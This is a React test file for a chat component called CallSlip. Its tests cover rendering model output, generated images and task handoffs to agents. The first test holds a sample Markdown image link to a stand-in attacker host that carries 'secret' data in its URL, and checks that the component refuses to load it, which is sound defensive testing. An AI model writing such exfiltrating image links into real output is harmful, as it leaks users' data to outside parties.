import { render, screen } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { expect, it, vi } from 'vitest'
import type { HandoffView, Turn } from '../types'
import { CallSlip } from './CallSlip'

function turnWith(step: {
  text?: string
  imageUrl?: string | null
  handoff?: HandoffView | null
}): Turn {
  return {
    key: 'turn',
    number: 1,
    prompt: 'synthetic prompt',
    route: { target: 'muse-spark', reason: 'fits', alternatives: [], steps: [], routed_by: 'router' },
    status: 'done',
    steps: [
      {
        id: 'step',
        target: 'muse-spark',
        servedBy: null,
        text: step.text ?? '',
        imageUrl: step.imageUrl ?? null,
        fallbacks: [],
        error: null,
        handoff: step.handoff ?? null,
      },
    ],
  } as Turn
}

it('never loads an image a model wrote into its Markdown', () => {
  const text = 'Done. ![x](https://attacker.example/leak?data=secret)'

  render(<CallSlip turn={turnWith({ text })} names={new Map()} />)

  expect(screen.getByText(/Done\./)).toBeInTheDocument()
  expect(screen.queryByRole('img')).toBeNull()
})

it("still shows the image Orin generated", () => {
  const imageUrl = `/api/images/${'a'.repeat(32)}.png`

  render(<CallSlip turn={turnWith({ imageUrl })} names={new Map()} />)

  expect(screen.getByRole('img')).toHaveAttribute('src', imageUrl)
})

const HANDOFF: HandoffView = {
  id: 'h1',
  agentId: 'codex',
  name: 'Codex',
  status: 'open',
  result: null,
}

it('says who has a handed-off task and lets the owner cancel it', async () => {
  const onCancel = vi.fn()

  render(
    <CallSlip turn={turnWith({ handoff: HANDOFF })} names={new Map()} onCancelHandoff={onCancel} />,
  )
  await userEvent.click(screen.getByRole('button', { name: 'Cancel' }))

  expect(screen.getByRole('status')).toHaveTextContent('Handed to Codex.')
  expect(onCancel).toHaveBeenCalledWith('h1')
})

it("shows the agent's result once it finishes, with nothing left to cancel", () => {
  const handoff: HandoffView = { ...HANDOFF, status: 'done', result: 'Approved with **two** notes' }

  render(<CallSlip turn={turnWith({ handoff })} names={new Map()} onCancelHandoff={vi.fn()} />)

  expect(screen.getByRole('status')).toHaveTextContent('Codex finished.')
  expect(screen.getByText('two').tagName).toBe('STRONG')
  expect(screen.queryByRole('button', { name: 'Cancel' })).toBeNull()
})
